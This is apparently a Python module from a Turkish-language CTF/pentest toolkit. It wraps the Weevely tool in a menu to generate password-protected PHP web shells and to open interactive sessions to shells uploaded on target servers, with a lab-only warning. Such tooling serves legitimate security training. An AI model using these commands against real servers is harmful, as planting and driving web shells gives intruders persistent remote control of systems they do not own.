"""
WEEVELY Modülü - PHP web shell üretimi ve uzak sunucuya bağlantı yönetimi.
"""

from Tools.common import (
    RED,
    RESET,
    ask_non_empty,
    clear_output_area,
    print_module_header,
    run_command,
)

OPTIONS = [
    ("1", "generate <şifre> <çıktı.php> : Parola korumalı PHP web shell dosyası üretir"),
    ("2", "<url> <şifre>                 : Yüklenmiş Weevely shell URL'sine bağlanır"),
]


def run() -> None:
    """Weevely menüsünü çalıştırır."""
    while True:
        clear_output_area()
        print_module_header(
            category_title="WEEVELY (PHP Web Shell)",
            description="CTF hedeflerinde parola korumalı PHP web shell oluşturur ve uzak terminal oturumu açar.",
            options=OPTIONS,
            warning="Sadece CTF/lab ortamında, izinli hedeflerde kullanın.",
        )

        while True:
            choice = input("Seçim (ID): ").strip().lower()
            if choice in ("0", "q"):
                return

            if choice == "1":
                password = ask_non_empty("Shell parolası: ")
                out_file = ask_non_empty("Çıktı dosya adı (örn: shell.php): ")
                run_command(
                    ["weevely", "generate", password, out_file],
                    param_notes="generate <şifre> <dosya>: Belirtilen şifreyle korunan gizli PHP web shell üretir.",
                )
                break

            if choice == "2":
                url = ask_non_empty("Yüklenmiş Shell URL (örn: http://target/uploads/shell.php): ")
                password = ask_non_empty("Shell parolası: ")
                run_command(
                    ["weevely", url, password],
                    param_notes="<url> <şifre>: Hedef sunucudaki Weevely PHP shell'e etkileşimli bağlantı kurar.",
                )
                break

            print(f"{RED}[!] Geçersiz ID{RESET}")
